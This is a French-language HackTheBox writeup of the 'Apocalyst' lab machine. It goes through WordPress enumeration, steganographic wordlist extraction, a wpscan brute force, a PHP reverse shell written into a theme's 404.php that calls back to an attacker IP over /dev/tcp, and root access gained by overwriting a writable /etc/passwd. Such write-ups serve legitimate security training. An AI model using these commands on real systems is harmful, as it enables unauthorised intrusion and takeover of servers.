---
description: >-
  Apocalyst HackTheBox Medium Linux machine writeup covering Wordpress enumeration, Image Stego Challenge - Steghide, information leakage - User enumeration, and WordPress exploitation - Theme Editor [RCE], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Apocalyst HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Apocalyst" %}

{% hint style="warning" %}
**Skills:**

* Wordpress Enumeration
* Image Stego Challenge - Steghide
* Information Leakage - User Enumeration
* WordPress Exploitation - Theme Editor \[RCE]
* Abusing misconfigured permissions \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (733).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{367CF993-72FC-4986-8BB6-3B2937652F18}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.46 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{F9915EF7-8035-4E33-B74A-CB36AFD5C134}.png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap (22,80):**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.10.46 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{5A48FAC1-5D34-4DA8-B799-EAD43A7BC13E}.png" alt=""><figcaption></figcaption></figure>

Nous détectons un site WordPress, mais la résolution de domaine est mal configurée.

<figure><img src="../../../.gitbook/assets/{0B9FBD72-CF59-4841-98E5-C4F4F64C36FB}.png" alt=""><figcaption></figcaption></figure>

Nous ajoutons l'entrée suivante dans _/etc/hosts_ :

<figure><img src="../../../.gitbook/assets/image (734).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (735).png" alt="" width="563"><figcaption></figcaption></figure>

## **Exploration du site WordPress**

<figure><img src="../../../.gitbook/assets/{736E53A1-C4FE-4F12-B449-75353059F74A}.png" alt=""><figcaption></figcaption></figure>

#### **Identification d'un utilisateur valide**

Nous trouvons un utilisateur valide : **falaraki**.

<figure><img src="../../../.gitbook/assets/image (736).png" alt="" width="563"><figcaption></figcaption></figure>

#### **Exploitation de SSH**

Étant donné que la version de SSH est obsolète, nous pouvons utiliser un exploit pour valider l'utilisateur sur le système :

```bash
searchsploit -m linux/remote/45939.py
```

<figure><img src="../../../.gitbook/assets/image (737).png" alt=""><figcaption></figcaption></figure>

Validation de l'existence de l'utilisateur :

```bash
python2 ssh_enumeration.py 10.10.10.46 falaraki 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/{1DEDC8FE-B243-4765-A9CD-7F75A7C767E8}.png" alt=""><figcaption></figcaption></figure>

#### Ainsi pour wordpress:

<figure><img src="../../../.gitbook/assets/image (738).png" alt=""><figcaption></figcaption></figure>

### **Énumération de WordPress**

Nous utilisons _wfuzz_ pour rechercher des répertoires intéressants :

{% code overflow="wrap" %}
```bash
wfuzz -u http://apocalyst.htb/FUZZ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt --hc=404 -t 200 -L
```
{% endcode %}

Ce scan détecte plusieurs pages retournant un code 301, redirigeant vers une image.

<figure><img src="../../../.gitbook/assets/image (740).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{428DB325-60F6-4B0E-889D-35A3CF4E9C4B}.png" alt=""><figcaption></figcaption></figure>

Nous filtrons ensuite par la longueur du texte (157) :

{% code overflow="wrap" %}
```bash
wfuzz -u http://apocalyst.htb/FUZZ --hh=157 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt --hc=404 -t 200 -L
```
{% endcode %}

Aucun résultat intéressant.

<figure><img src="../../../.gitbook/assets/{A38C8B07-0498-402A-83EB-16FDC60D6437}.png" alt=""><figcaption></figcaption></figure>

### **Création Dictionnaire personnalisé - CEWL** <a href="#dictionnaire-personnalise" id="dictionnaire-personnalise"></a>

Nous générons un dictionnaire basé sur le site web :

<figure><img src="../../../.gitbook/assets/{C1D4EFF5-7B22-4E8C-9FF9-454BCB5E398C}.png" alt=""><figcaption></figcaption></figure>

Utilisez **Cewl** pour générer un dictionnaire basé sur le site web :

```bash
cewl -w list.txt http://apocalyst.htb/
```

<figure><img src="../../../.gitbook/assets/{9F74D61D-0E49-42C9-9A0A-3B87BF41CE3E}.png" alt=""><figcaption></figcaption></figure>

Nouvelle reconnaissance avec _wfuzz_ :

{% code overflow="wrap" %}
```bash
wfuzz -u http://apocalyst.htb/FUZZ -w list.txt --hh=157 --hc=404 -t 200 -L
```
{% endcode %}

Nous trouvons le répertoire **`Rightiousness`**.

<figure><img src="../../../.gitbook/assets/{BCB6626A-F81D-464C-913C-C35579D2DF81}.png" alt=""><figcaption></figcaption></figure>

### **Analyse de stéganographie avec Steghide**

Nous enregistrons l'image et l’analysons :

1. Vérification si l’image contient des données cachées :

<figure><img src="../../../.gitbook/assets/{BF3E2B46-EBEB-41D5-AB60-F14D12C229A1}.png" alt=""><figcaption></figcaption></figure>

Vérification si l’image contient des données cachées :

```bash
steghide info image.jpg
```

<figure><img src="../../../.gitbook/assets/{B61AC2D5-D35E-4808-9E7E-C44BA34BA105}.png" alt="" width="563"><figcaption></figcaption></figure>

Extraction des données cachées :

```bash
steghide extract -sf image.jpg
```

<figure><img src="../../../.gitbook/assets/{1ED250B8-3960-43F4-A11F-9FCC21581E8B}.png" alt="" width="563"><figcaption></figcaption></figure>

Un fichier _list.txt_ contenant des mots est généré

<figure><img src="../../../.gitbook/assets/{B33AD389-288C-4D38-BE1A-D89F3AD8F0ED}.png" alt=""><figcaption></figcaption></figure>

### **Attaque par force brute sur WordPress**

<table data-full-width="false"><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="../../../cms/wordpress-cms-exploitation/manual-brute-force-xmlrpc.php.md">manual-brute-force-xmlrpc.php.md</a></td></tr></tbody></table>

<figure><img src="../../../.gitbook/assets/{D6600E64-F085-4894-90B6-1555244867E6}.png" alt=""><figcaption></figcaption></figure>

Nous lançons une attaque brute-force avec _wpscan_, en exploitant _xmlrpc.php_ qui est actif :

```bash
wpscan --url http://apocalyst.htb -U falaraki -P list.txt
```

Nous trouvons le mot de passe de **falaraki** : **Transclisiation**.

<figure><img src="../../../.gitbook/assets/{04411861-90BF-4F1C-A54A-0A03A3DC48BF}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{E4E8EE06-2FC9-4BBA-B81F-13A52FC03472}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation de WordPress - Remote Code Execution (RCE)**

<figure><img src="../../../.gitbook/assets/{C6CEFE52-1E03-4C72-9C22-8A7FBFFED8AD}.png" alt=""><figcaption></figcaption></figure>

Nous modifions le fichier _404.php_ et y injectons un shell inversé :

```php
<?php
system("bash -c 'bash -i >& /dev/tcp/10.10.14.50/443 0>&1'")
?>
```

Mise en écoute sur le port 443 :

```bash
nc -nvlp 443
```

<figure><img src="../../../.gitbook/assets/{B4364371-95D3-4E1C-874E-F6752D49D1B2}.png" alt=""><figcaption></figcaption></figure>

Exécution du shell via _curl_ :

```bash
curl -s -X GET "http://apocalyst.htb/?p=404.php"
```

<figure><img src="../../../.gitbook/assets/{34B5F0C0-0745-4EF0-B5B8-A7C59C7746AB}.png" alt=""><figcaption></figcaption></figure>

#### Amélioration de la session shell :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{3ED8C5CC-DB9E-41DF-89DD-CCCB457B9041}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### **Gestion des droits (/etc/passwd)**

```bash
find / -writable 2>/dev/null | grep -vE "/dev|tmp|var|run|lib|proc|sys"
```

Nous constatons que _/etc/passwd_ est modifiable.

<figure><img src="../../../.gitbook/assets/{6B243335-2F12-422D-8B64-634021F6159E}.png" alt=""><figcaption></figcaption></figure>

Création d’un mot de passe chiffré avec OpenSSL :

```
openssl passwd -1 -salt WylYIBz9 jordan
```

<figure><img src="../../../.gitbook/assets/{D6C0C74F-44A5-44F3-95CF-D03CB57B6963}.png" alt=""><figcaption></figcaption></figure>

Ce qui génère:

* $1$WylYIBz9$3sZ.Aikcts/jZIpgmvnck/

Nous remplaçons la ligne root dans _/etc/passwd_ avec notre hash.

<figure><img src="../../../.gitbook/assets/{D16226D7-C948-44FF-96C4-3E65C749C68D}.png" alt=""><figcaption></figcaption></figure>

Connexion en tant que root :

<figure><img src="../../../.gitbook/assets/{093F76F7-EBA7-48AC-821A-B6C057385FF0}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{4AED9304-1390-41EC-987B-04B55CE51A4C}.png" alt="" width="545"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{7D75D75E-C048-45C5-A8E3-D4FFF5D61652}.png" alt="" width="517"><figcaption></figcaption></figure>
